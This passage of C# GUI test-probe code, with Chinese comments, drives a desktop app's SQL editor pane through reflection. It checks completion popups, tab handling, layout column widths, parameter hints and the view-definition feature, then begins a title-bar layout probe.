                                            closeM.Invoke(paneEl, null);   // 关当前（回到第1张）
                                            closeM.Invoke(paneEl, null);   // 关最后一张 → 空编辑器占位（不重生）
                                            int afterClose = (int)tabCountP.GetValue(paneEl, null);
                                            int activeClosed = activeP9 != null ? (int)activeP9.GetValue(paneEl, null) : 0;
                                            bool emptyState = afterClose == 0 && activeClosed == -1
                                                && editorHook.GetValue(paneEl, null) == null
                                                && (emptyShownP == null || (bool)emptyShownP.GetValue(paneEl, null));
                                            addTabM.Invoke(paneEl, null);   // 空态 + 号回来（后续 C10-C12 需要活编辑器）
                                            var eNow = editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox;
                                            bool respawn = eNow != null && (int)tabCountP.GetValue(paneEl, null) == 1;
                                            // 补全总闸：关→关已开弹窗+强制不弹；开→恢复
                                            compToggleM.Invoke(paneEl, null);
                                            bool offNow = !(bool)compOnP.GetValue(paneEl, null);
                                            eNow.Text = "SELECT * FROM dbo.Or";
                                            eNow.CaretIndex = eNow.Text.Length;
                                            eNow.UpdateLayout();
                                            forceM.Invoke(paneEl, null);
                                            bool stayedClosed = !((bool)openP9.GetValue(paneEl, null));
                                            compToggleM.Invoke(paneEl, null);
                                            bool onNow = (bool)compOnP.GetValue(paneEl, null);
                                            forceM.Invoke(paneEl, null);
                                            bool reopened = (bool)openP9.GetValue(paneEl, null);
                                            tabsOk = isolated && switchedBack && emptyState && respawn
                                                && offNow && stayedClosed && onNow && reopened;
                                            tabsDetail = "isolated=" + (isolated ? 1 : 0) + " back=" + (switchedBack ? 1 : 0)
                                                + " afterClose=" + afterClose + " empty=" + (emptyState ? 1 : 0)
                                                + " respawn=" + (respawn ? 1 : 0) + " gateOff=" + (offNow ? 1 : 0)
                                                + " stayedClosed=" + (stayedClosed ? 1 : 0) + " reopened=" + (reopened ? 1 : 0);
                                        }
                                        else tabsDetail = "no-hook";
                                    }
                                    catch (Exception ex9) { tabsDetail = "ex:" + ex9.GetType().Name + ":" + ex9.Message; }
                                    // C10 真实 TextInput 打字取证：RaiseEvent(TextCompositionEventArgs)=
                                    // TextBox 真插入管线（含 PreviewTextInput/TextChanged/SelectionChanged
                                    // 真实时序——键盘光标原子前进，程序 SelectedText 模拟不出）。
                                    try
                                    {
                                        var openP10 = paneT.GetProperty("GuiTestCompletionOpen", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var closeLogP = paneT.GetProperty("GuiTestCloseLog", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var resetLogM = paneT.GetMethod("GuiTestResetCloseLog", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        if (openP10 != null && closeLogP != null && resetLogM != null)
                                        {
                                            var e10 = editorHook.GetValue(paneEl, null) as System.Windows.Controls.TextBox;   // 活动编辑器（DFS 会撞状态栏过滤框）
                                            if (e10 == null) { flickDetail = "no-editor"; }
                                            else
                                            {
                                            e10.Text = "";
                                            e10.Focus();
                                            e10.CaretIndex = 0;
                                            resetLogM.Invoke(paneEl, null);
                                            System.Action<char> typeChar = ch =>
                                            {
                                                var comp = new System.Windows.Input.TextComposition(
                                                    System.Windows.Input.InputManager.Current, e10, ch.ToString());
                                                var targs = new System.Windows.Input.TextCompositionEventArgs(
                                                    System.Windows.Input.InputManager.Current.PrimaryKeyboardDevice, comp);
                                                targs.RoutedEvent = System.Windows.Input.TextCompositionManager.TextInputEvent;
                                                e10.RaiseEvent(targs);
                                            };
                                            // 阶段1：连打 "SELECT Or"（防抖中不开窗）→ 停顿 450ms → 应开窗
                                            foreach (var ch in "SELECT Or") typeChar(ch);
                                            var frame10 = new System.Windows.Threading.DispatcherFrame();
                                            var wait10 = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromMilliseconds(450) };
                                            wait10.Tick += (s10, e11) => { wait10.Stop(); frame10.Continue = false; };
                                            wait10.Start();
                                            System.Windows.Threading.Dispatcher.PushFrame(frame10);
                                            bool openedAfterPause = (bool)openP10.GetValue(paneEl, null);
                                            // 阶段2：连打 "zzz"（弹窗开着→每键直评估→零候选须保持开，不得关了再开）
                                            var st2 = new System.Text.StringBuilder();
                                            foreach (var ch in "zzz")
                                            {
                                                typeChar(ch);
                                                main.Dispatcher.Invoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { }));
                                                st2.Append((bool)openP10.GetValue(paneEl, null) ? '1' : '0');
                                            }
                                            string closes = closeLogP.GetValue(paneEl, null) as string ?? "";
                                            string first10 = paneT.GetProperty("GuiTestCompletionFirstItem", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) != null
                                                ? (paneT.GetProperty("GuiTestCompletionFirstItem", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic).GetValue(paneEl, null) as string ?? "-") : "-";
                                            flickOk = openedAfterPause && st2.ToString() == "111" && closes.Length == 0;
                                            flickDetail = "opened=" + (openedAfterPause ? 1 : 0) + " phase2=[" + st2 + "] closes=[" + closes + "] first=[" + first10 + "]";
                                            }
                                        }
                                        else flickDetail = "no-hook";
                                    }
                                    catch (Exception ex10) { flickDetail = "ex:" + ex10.GetType().Name + ":" + ex10.Message; }
                                }
                                else colorDetail = "no-editor";
                            }
                            else colorDetail = "no-pane";
                        }
                        catch (Exception ex) { colorDetail = "ex:" + ex.GetType().Name + ":" + ex.Message; }
                        // C5 仅右栏白条取证（2026-10-25 用户实录：SQL 页签右侧 ~356px 亮色竖条，
                        // #F8F9FA=亮色 PanelBg 默认值）：切仅右栏→整窗渲染→右缘 30% 近白像素
                        // 计数+各层几何转储（win/host/mainArea三列/卡片/内容区/SQL页签）。
                        bool stripOk = false;
                        string stripDetail = "-";
                        try
                        {
                            main.GuiTestApplyLayoutMode(false, false, true);   // 仅右栏
                            main.UpdateLayout();
                            main.Dispatcher.Invoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { }));
                            main.UpdateLayout();
                            string geo = main.GuiTestRightPaneGeometry();
                            int w4 = Math.Max(1, (int)main.ActualWidth), h4 = Math.Max(1, (int)main.ActualHeight);
                            var rtb4 = new System.Windows.Media.Imaging.RenderTargetBitmap(w4, h4, 96, 96,
                                System.Windows.Media.PixelFormats.Pbgra32);
                            rtb4.Render(main);
                            var px4 = new byte[w4 * h4 * 4];
                            rtb4.CopyPixels(px4, w4 * 4, 0);
                            int white = 0;
                            for (int y = (int)(h4 * 0.08); y < (int)(h4 * 0.96); y += 2)
                                for (int x = (int)(w4 * 0.70); x < w4 - 2; x += 2)
                                {
                                    int o = (y * w4 + x) * 4;
                                    if (px4[o + 3] > 200 && px4[o] > 235 && px4[o + 1] > 235 && px4[o + 2] > 235) white++;
                                }
                            bool darkHost = WinAgent.UI.Wpf.SettingsTheme.IsDark;
                            stripOk = !darkHost || white < 50;   // 亮色主题白像素口径无效（窗底即白），另用填满几何闸
                            // 填满几何闸（宿主/主题无关）：仅右栏下 mainArea 三列实宽和必须≈槽宽——
                            // 旧 bug：SetChatPaneOpen 铺右栏用滞后的网格 ActualWidth，卡片差数百 px
                            // 够不到右缘，露窗底色带（白条宿主侧根因，探针实测差 277px）。
                            try
                            {
                                var m5 = System.Text.RegularExpressions.Regex.Match(geo, @"maW=(\d+) maCols=(\d+)\+(\d+)\+(\d+)");
                                if (m5.Success)
                                {
                                    int maW5 = int.Parse(m5.Groups[1].Value);
                                    int sum5 = int.Parse(m5.Groups[2].Value) + int.Parse(m5.Groups[3].Value) + int.Parse(m5.Groups[4].Value);
                                    bool fillOk = Math.Abs(sum5 - maW5) <= 2;
                                    if (!fillOk) geo += " FILL-GAP=" + (maW5 - sum5);
                                    stripOk = stripOk && fillOk;
                                }
                                else stripOk = false;
                            }
                            catch { stripOk = false; }
                            stripDetail = "whitePx=" + white + " geo=[" + geo + "]";
                            // C5b 面板内固化阴性对照+根治验证（确定性口径，全程仅右栏不切布局）：
                            // 把右列冻到比星号分配窄 300px（等价 GridSplitter 拖动固化效果——
                            // 二者都改列定义为像素宽）→ 面板不变而列和缩 300（=面板内露底色带）→
                            // RestoreElasticAfterSplitDrag 还原 → 列和回铺面板。真实拖动接线
                            // （DragCompleted→Restore）由插件单测 SqlPaneLayoutTests 锁。
                            bool healOk = false;
                            string healDetail = "-";
                            try
                            {
                                var paneGrid = main.GuiTestOpenSqlSideTab() as System.Windows.Controls.Grid;
                                if (paneGrid != null && paneGrid.ColumnDefinitions.Count > 2)
                                {
                                    System.Func<double> colSum = () => paneGrid.ColumnDefinitions.Sum(c => c.ActualWidth);
                                    double paneW = paneGrid.ActualWidth;
                                    double starNow = paneGrid.ColumnDefinitions[2].ActualWidth;
                                    paneGrid.ColumnDefinitions[2].Width = new System.Windows.GridLength(
                                        Math.Max(160, starNow - 300), System.Windows.GridUnitType.Pixel);
                                    main.UpdateLayout();
                                    double gapFrozen = Math.Max(0, paneW - colSum());
                                    var restoreM = paneGrid.GetType().GetMethod("RestoreElasticAfterSplitDrag",
                                        System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    bool hookFound = restoreM != null;
                                    if (hookFound) restoreM.Invoke(paneGrid, null);
                                    main.UpdateLayout();
                                    double gapHealed = Math.Max(0, paneGrid.ActualWidth - colSum());
                                    healOk = gapFrozen > 50 && hookFound && gapHealed <= 1.5;
                                    healDetail = "pane=" + (int)paneW + " gapFrozen=" + (int)gapFrozen + " gapHealed=" + (int)gapHealed
                                        + " hook=" + (hookFound ? 1 : 0) + " cols=[" + string.Join("+",
                                            paneGrid.ColumnDefinitions.Select(c => ((int)c.ActualWidth).ToString())) + "]";
                                }
                                else healDetail = "no-pane-grid";
                            }
                            catch (Exception ex5) { healDetail = "ex:" + ex5.GetType().Name + ":" + ex5.Message; }
                            // C5c 仅右栏下（再）开页签路径（用户第二次实录：点空态启动器开 SQL →
                            // OpenRegisteredPane→ApplyDocPaneColumns 按 42% 公式宽覆盖铺满 → 卡片
                            // 缩到 ~620 露大片窗底色）：真实路径重开页签后填满几何必须仍成立。
                            bool reopenOk = false;
                            string reopenDetail = "-";
                            try
                            {
                                main.GuiTestOpenRegisteredPane("plugin:sql");
                                main.UpdateLayout();
                                string geo2 = main.GuiTestRightPaneGeometry();
                                var m5c = System.Text.RegularExpressions.Regex.Match(geo2, @"maW=(\d+) maCols=(\d+)\+(\d+)\+(\d+)");
                                if (m5c.Success)
                                {
                                    int maW5c = int.Parse(m5c.Groups[1].Value);
                                    int sum5c = int.Parse(m5c.Groups[2].Value) + int.Parse(m5c.Groups[3].Value) + int.Parse(m5c.Groups[4].Value);
                                    reopenOk = Math.Abs(sum5c - maW5c) <= 2;
                                    reopenDetail = "sum=" + sum5c + " slot=" + maW5c + (reopenOk ? "" : " FILL-GAP=" + (maW5c - sum5c)) + " geo=[" + geo2 + "]";
                                }
                                else reopenDetail = "geo-unparsed=[" + geo2 + "]";
                            }
                            catch (Exception ex5c) { reopenDetail = "ex:" + ex5c.GetType().Name + ":" + ex5c.Message; }
                            stripOk = stripOk && healOk && reopenOk;
                            stripDetail += " heal=[" + (healOk ? "ok" : healDetail) + "] reopen=[" + (reopenOk ? "ok" : reopenDetail) + "]";
                            main.GuiTestApplyLayoutMode(true, true, true);   // 还原全开，不留给后续断言残留
                        }
                        catch (Exception ex4) { stripDetail = "ex:" + ex4.GetType().Name + ":" + ex4.Message; }
                        // C11 参数信息探针（UI 线程内；评估无防抖——泵一帧足够）
                        try
                        {
                            var phPane = main.GuiTestOpenSqlSideTab();   // 幂等——本块在 paneEl 作用域外，自取引用
                            var phPaneT = phPane != null ? phPane.GetType() : null;
                            var phOpenP = phPaneT != null ? phPaneT.GetProperty("GuiTestParamHintOpen", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            var phTextP = phPaneT != null ? phPaneT.GetProperty("GuiTestParamHintTexts", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            if (phPane != null && phOpenP != null && phTextP != null)
                            {
                                var phStateT = phPaneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlPaneState");
                                var phDefaultP = phStateT != null ? phStateT.GetProperty("Default", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                                var phState = phDefaultP != null ? phDefaultP.GetValue(null, null) : null;
                                var phMark = phStateT != null ? phStateT.GetMethod("TestMarkConnected", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                                var phCatP = phStateT != null ? phStateT.GetProperty("Catalog", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                                if (phState != null && phMark != null && phCatP != null)
                                {
                                    phMark.Invoke(phState, new object[] { "probe", "ProbeDb", "sa", null });   // 第4参 profileName（07f468d 起）——反射不补默认值
                                    var phCat = phCatP.GetValue(phState, null);
                                    var phCatT = phCat.GetType();
                                    var phSeedObjs = phCatT.GetMethod("TestSeedObjects", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    var phSeedPars = phCatT.GetMethod("TestSeedParameters", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    var phObjT = phPaneT.Assembly.GetType("WinAgent.Sql.Plugin.CatalogObject");
                                    var phMetaT = phPaneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlParameterMeta");
                                    if (phSeedObjs != null && phSeedPars != null && phObjT != null && phMetaT != null)
                                    {
                                        var phObjList = (System.Collections.IList)Activator.CreateInstance(typeof(List<>).MakeGenericType(phObjT));
                                        var phO1 = Activator.CreateInstance(phObjT);
                                        phObjT.GetField("Kind").SetValue(phO1, "proc");
                                        phObjT.GetField("Schema").SetValue(phO1, "dbo");
                                        phObjT.GetField("Name").SetValue(phO1, "usp_probe");
                                        phObjList.Add(phO1);
                                        phSeedObjs.Invoke(phCat, new object[] { "ProbeDb", phObjList, false });
                                        var phMetaList = (System.Collections.IList)Activator.CreateInstance(typeof(List<>).MakeGenericType(phMetaT));
                                        var phM1 = Activator.CreateInstance(phMetaT);
                                        phMetaT.GetField("Name").SetValue(phM1, "@a");
                                        phMetaT.GetField("Type").SetValue(phM1, "varchar(50)");
                                        phMetaList.Add(phM1);
                                        var phM2 = Activator.CreateInstance(phMetaT);
                                        phMetaT.GetField("Name").SetValue(phM2, "@b");
                                        phMetaT.GetField("Type").SetValue(phM2, "int");
                                        phMetaT.GetField("Out").SetValue(phM2, "OUT");
                                        phMetaList.Add(phM2);
                                        phSeedPars.Invoke(phCat, new object[] { "ProbeDb", "dbo", "usp_probe", phMetaList });
                                        var phEditorP = phPaneT.GetProperty("GuiTestEditor", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var phEd = phEditorP != null ? phEditorP.GetValue(phPane, null) as System.Windows.Controls.TextBox : null;   // 活动编辑器直取（DFS 会撞状态栏过滤框）
                                        if (phEd != null)
                                        {
                                            phEd.Text = "SELECT 1";   // 先关旧弹窗/清语境
                                            phEd.CaretIndex = phEd.Text.Length;
                                            phEd.UpdateLayout();
                                            phEd.Text = "EXEC dbo.usp_probe ";
                                            phEd.CaretIndex = 0;
                                            phEd.CaretIndex = phEd.Text.Length;   // SelectionChanged → EvaluateParamHint（真实事件路径）
                                            phEd.UpdateLayout();
                                            var phFrame = new System.Windows.Threading.DispatcherFrame();
                                            System.Windows.Threading.Dispatcher.CurrentDispatcher.BeginInvoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { phFrame.Continue = false; }));
                                            System.Windows.Threading.Dispatcher.PushFrame(phFrame);
                                            bool phOpen = phOpenP.GetValue(phPane, null) is bool phB && phB;
                                            var phText = phTextP.GetValue(phPane, null) as string ?? "";
                                            paramHintOk = phOpen && phText.Contains("**@a varchar(50)**");
                                            paramHintDetail = (phOpen ? "ok" : "not-open") + " texts=[" + phText + "]"
                                                + " edText=[" + (phEd.Text ?? "") + "]";
                                        }
                                        else paramHintDetail = "no-editor";
                                    }
                                    else paramHintDetail = "no-seed-hooks";
                                }
                                else paramHintDetail = "no-state-hooks";
                            }
                            else paramHintDetail = "no-hooks";
                        }
                        catch (Exception exPh) { paramHintDetail = "ex:" + exPh.GetType().Name + ":" + exPh.Message; }
                        // C12 查看定义探针（排最后——新页签改共享编辑器态；服务静态缝回放全生产路径）：
                        // 编辑器打对象名 → TryViewDefinitionAtCaret → 断言新页签标题+正文与建对象
                        // 原脚本（CREATE 原文直出，2026-10-28 用户裁定）逐字节相等（防格帽截断回归）。
                        try
                        {
                            var dfPane = main.GuiTestOpenSqlSideTab();   // 幂等——与 C11 同一面板
                            var dfPaneT = dfPane != null ? dfPane.GetType() : null;
                            var dfCountP = dfPaneT != null ? dfPaneT.GetProperty("GuiTestTabCount", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            var dfTitleM = dfPaneT != null ? dfPaneT.GetMethod("GuiTestTabTitleAt", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            var dfTextM = dfPaneT != null ? dfPaneT.GetMethod("GuiTestTabTextAt", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            var dfTryM = dfPaneT != null ? dfPaneT.GetMethod("TryViewDefinitionAtCaret", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            var dfSvcT = dfPaneT != null ? dfPaneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlDefinitionService") : null;
                            var dfBatchT = dfPaneT != null ? dfPaneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlBatchResult") : null;
                            var dfSetT = dfPaneT != null ? dfPaneT.Assembly.GetType("WinAgent.Sql.Plugin.SqlResultSet") : null;
                            var dfSeamF = dfSvcT != null ? dfSvcT.GetField("TestQuery", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic) : null;
                            if (dfPane != null && dfCountP != null && dfTitleM != null && dfTextM != null && dfTryM != null && dfSeamF != null && dfBatchT != null && dfSetT != null)
                            {
                                _probeDefBatchT = dfBatchT;
                                _probeDefSetT = dfSetT;
                                // 回放桥：宿主无插件编译期引用——DynamicMethod 转插件签名 Func<,,>
                                var dfParsT = typeof(System.Collections.Generic.List<System.Data.SqlClient.SqlParameter>);
                                var dfFuncT = typeof(System.Func<,,>).MakeGenericType(typeof(string), dfParsT, dfBatchT);
                                var dfDm = new System.Reflection.Emit.DynamicMethod("defReplay", dfBatchT, new[] { typeof(string), dfParsT }, typeof(Program).Module, true);
                                var dfIl = dfDm.GetILGenerator();
                                dfIl.Emit(System.Reflection.Emit.OpCodes.Ldarg_0);   // call 不自动压参——显式 ldarg（漏=栈下溢 InvalidProgramException，scratch defreplay-check 实证）
                                dfIl.Emit(System.Reflection.Emit.OpCodes.Ldarg_1);
                                dfIl.Emit(System.Reflection.Emit.OpCodes.Call, typeof(Program).GetMethod("ProbeDefReplay", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic));
                                dfIl.Emit(System.Reflection.Emit.OpCodes.Castclass, dfBatchT);
                                dfIl.Emit(System.Reflection.Emit.OpCodes.Ret);
                                dfSeamF.SetValue(null, dfDm.CreateDelegate(dfFuncT));
                                try
                                {
                                    var dfEditorP = dfPaneT.GetProperty("GuiTestEditor", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                    var dfEd = dfEditorP != null ? dfEditorP.GetValue(dfPane, null) as System.Windows.Controls.TextBox : null;   // 活动编辑器直取（DFS 会撞状态栏过滤框）
                                    if (dfEd != null)
                                    {
                                        int dfBefore = (int)dfCountP.GetValue(dfPane, null);
                                        dfEd.Text = "dbo.usp_probe";
                                        dfEd.CaretIndex = 7;
                                        dfEd.UpdateLayout();
                                        bool dfFired = dfTryM.Invoke(dfPane, null) is bool dfB && dfB;
                                        var dfDeadline = System.DateTime.UtcNow.AddSeconds(3);
                                        int dfAfter = dfBefore;
                                        while (System.DateTime.UtcNow < dfDeadline)
                                        {
                                            var dfFrame = new System.Windows.Threading.DispatcherFrame();
                                            System.Windows.Threading.Dispatcher.CurrentDispatcher.BeginInvoke(System.Windows.Threading.DispatcherPriority.Background, new Action(() => { dfFrame.Continue = false; }));
                                            System.Windows.Threading.Dispatcher.PushFrame(dfFrame);
                                            dfAfter = (int)dfCountP.GetValue(dfPane, null);
                                            if (dfAfter == dfBefore + 1) break;
                                        }
                                        var dfTitle = dfAfter > dfBefore ? dfTitleM.Invoke(dfPane, new object[] { dfAfter - 1 }) as string : null;
                                        var dfText = dfAfter > dfBefore ? dfTextM.Invoke(dfPane, new object[] { dfAfter - 1 }) as string : null;
                                        var dfStatusP = dfPaneT.GetProperty("GuiTestStatusText", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var dfOpeningP = dfPaneT.GetProperty("GuiTestDefOpening", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                                        var dfStatus = dfStatusP != null ? dfStatusP.GetValue(dfPane, null) as string : null;
                                        var dfOpening = dfOpeningP != null && dfOpeningP.GetValue(dfPane, null) is bool dfO && dfO;
                                        var dfExpected = "CREATE PROCEDURE dbo.usp_probe\r\nAS\r\nRETURN 0\r\n";
                                        defOk = dfFired && dfAfter == dfBefore + 1 && dfTitle == "dbo.usp_probe" && string.Equals(dfText, dfExpected, System.StringComparison.Ordinal);
                                        defDetail = (dfFired ? "fired" : "not-fired")
                                            + " tabs=" + dfBefore + "->" + dfAfter
                                            + " opening=" + dfOpening
                                            + " status=[" + dfStatus + "]"
                                            + " title=[" + dfTitle + "]"
                                            + " text=[" + (dfText == null ? "null" : (dfText.Length == dfExpected.Length && dfText == dfExpected ? "byte-exact" : "len=" + dfText.Length + " head=" + System.Uri.EscapeDataString(dfText.Substring(0, System.Math.Min(40, dfText.Length))))) + "]";
                                    }
                                    else defDetail = "no-editor";
                                }
                                finally { dfSeamF.SetValue(null, null); }   // 还原生产路径
                            }
                            else defDetail = "no-hooks";
                        }
                        catch (Exception exDf) { defDetail = "ex:" + exDf.GetType().Name + ":" + exDf.Message; }
                        bool popupOk = !string.IsNullOrEmpty(popupText) && popupText != "(closed)" && popupText != "(no-hook)" && popupText.Length > 0;
                        result = (menuOk && launcherOk && scriptDomOk && colorOk && popupOk && commitOk && darkPaneOk && stripOk && chromeOk && editOk && typePopupOk && stringGateOk && tabsOk && flickOk && resAreaOk && paramHintOk && defOk ? "RESULT=PASS" : "RESULT=FAIL")
                            + " menu=[" + menu + "] launcher=[" + launcher + "]"
                            + " scriptdom=[" + (scriptDomOk ? "shadow-ok" : sdLoc) + "]"
                            + " highlight=[" + (colorOk ? "colored" : colorDetail) + "]"
                            + " popupText=[" + popupText + "]"
                            + " commit=[" + (commitOk ? "ok" : commitText) + "]"
                            + " darkPane=[" + (darkPaneOk ? "dark-ok" : darkDetail) + "]"
                            + " strip=[" + stripDetail + "]"
                            + " chrome=[" + (chromeOk ? "ok" : chromeDetail) + "]"
                            + " edit=[" + (editOk ? editDetail : editDetail) + "]"   // 常显 msPer（成功也报数——性能回归对比口径）
                            + " typePopup=[" + (typePopupOk ? "ok" : typePopupDetail) + "]"
                            + " stringGate=[" + (stringGateOk ? "ok" : stringGateDetail) + "]"
                            + " tabs=[" + (tabsOk ? "ok" : tabsDetail) + "]"
                            + " flicker=[" + (flickOk ? "ok" : flickDetail) + "]"
                            + " resArea=[" + (resAreaOk ? "ok" : resAreaDetail) + "]"
                            + " paramHint=[" + (paramHintOk ? "ok" : paramHintDetail) + "]"
                            + " def=[" + (defOk ? "ok" : defDetail) + "]";
                    });
                    return result;
                });
                File.WriteAllText(outFile, report ?? "null", new System.Text.UTF8Encoding(true));
                AppLogger.Info("[plugpaneprobe] " + report);
                exit = report != null && report.Contains("RESULT=PASS") ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            // 探针窗离屏（2026-10-28 二轮实证 tabs=[back=0] 偶发红根因）：窗在用户桌面弹出数秒，
            // 真实鼠标恰好点中页签 × → 关到零重生新编辑器 → C9 持有的 eOld 引用失效（isolated
            // 各条件恰好仍过、back 必挂）。离屏 + 不进任务栏=真实输入进不来；探针全部断言走
            // 反射直驱与 RenderTargetBitmap 像素采样，渲染不依赖窗口屏幕位置。
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { if (probeSettingsBackup != null) File.WriteAllText(probeSettingsPath, probeSettingsBackup); else File.Delete(probeSettingsPath); } catch { }   // 用户 settings.json 还原
            try { if (probeTabsBackup != null) File.WriteAllText(probeTabsPath, probeTabsBackup); else File.Delete(probeTabsPath); } catch { }   // 用户 tabs.json 还原
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[plugpaneprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--layoutprobe：标题栏栏位布局五键平铺端到端探针（2026-11-05 用户裁定：下拉
        /// 列表改全部显示在标题栏上）。①五键挂窗口按钮组最前（最小化左方，枚举顺序=index）+
        /// tooltip=组合名 ②逐键图标三块虚实（solid/ghost）=其组合且像素可见（形状建键一次成型）+初始选中=
        /// 三栏全开键（选中读数仅它为 1）③五键逐个真点：三栏意图与实际列宽双断言+选中位迁移
        /// （仅目标键选中）+图标形状恒定+标题行界内+仅右栏左缘命中 ④窄窗切换窗口按钮组恒在
        /// 窗内 ⑤仅右栏改窗宽右缘贴窗。收尾真实点回三栏全开。</summary>
        private static void RunLayoutProbe(string outFile, string pngDir)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var report = await Task.Run<string>(async () =>
                {
                    bool btnOk = false, iconOk = false, selOk = false, optsOk = false, restoreOk = false, narrowOk = false;
                    bool flushOk = false;   // ⑤ 仅右栏卡右缘贴窗（2026-11-04）
                    string btnD = "-", iconD = "-", selD = "-", optsD = "-", restoreD = "-", narrowD = "-";
                    string flushD = "-";
                    var fail = new List<string>();
                    try
                    {
                        // ①② 初始态（三栏全开）：五键挂位/枚举顺序/tooltip + 逐键图标形状/像素 + 初始选中=左中右键
                        var labels = new[] { "左栏 + 中栏", "中栏 + 右栏", "仅中栏", "仅右栏", "左栏 + 中栏 + 右栏" };
                        string ExpectSel(int hit) => string.Join(",", labels.Select((l, j) => l + ":" + (j == hit ? 1 : 0)));
                        var expect = new[]   // 用户枚举顺序：L/C/R 开合
                        {
                            new { L = true,  C = true,  R = false },
                            new { L = false, C = true,  R = true  },
                            new { L = false, C = true,  R = false },
                            new { L = false, C = false, R = true  },
                            new { L = true,  C = true,  R = true  }
                        };
                        var expectIcon = new[]
                        {
                            "L=solid C=solid R=ghost", "L=ghost C=solid R=solid", "L=ghost C=solid R=ghost",
                            "L=ghost C=ghost R=solid", "L=solid C=solid R=solid"
                        };
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            var btns = main.GuiTestLayoutModeButtons();
                            var caption = btns != null && btns.Length > 0 ? btns[0].Parent as System.Windows.Controls.Panel : null;
                            bool mount = btns != null && btns.Length == 5 && caption != null
                                && caption.Children.Count >= 8;   // 5 布局键 + 最小化/最大化/关闭
                            bool order = mount, tips = mount;
                            if (mount)
                                for (int i = 0; i < 5; i++)
                                {
                                    if (caption.Children.IndexOf(btns[i]) != i) order = false;   // 枚举顺序=挂位 index
                                    if ((btns[i].ToolTip as string ?? "") != labels[i]) tips = false;
                                }
                            btnOk = mount && order && tips;
                            btnD = "btns=" + (btns?.Length ?? -1) + " order=" + (order ? 1 : 0)
                                + " tips=" + (tips ? 1 : 0) + " capN=" + (caption?.Children.Count.ToString() ?? "-");

                            var layout = main.GuiTestLayoutRead();
                            var iconReads = new List<string>();
                            bool iconsOk = btns != null;
                            if (btns != null)
                                for (int i = 0; i < btns.Length; i++)
                                {
                                    var r = main.GuiTestLayoutIconRead(i);
                                    iconReads.Add(r);
                                    if (r != expectIcon[i]) iconsOk = false;
                                }
                            // 墨水可见性断言（明暗主题图标色相反，按不透明像素计数双主题通用）：
                            // 整行渲染口径——RenderTargetBitmap 单独 Render 按钮组容器/单键有丢
                            // 模板内容的怪象（实测单键与按钮组容器均 0 墨水，而整行 Border 渲染
                            // 墨水齐全），故渲染整个标题行，墨水>阈值即证图标真的画出来（配合
                            // 逐键 Fill/Stroke 属性断言与挂位断言共同钉死回归）。
                            int stripPx = CountOpaquePixels(RenderElement(main.GuiTestTitleRow()));
                            iconOk = iconsOk && stripPx > 400
                                && layout.Contains("L=1:") && layout.Contains("C=1:star") && layout.Contains("R=1:");
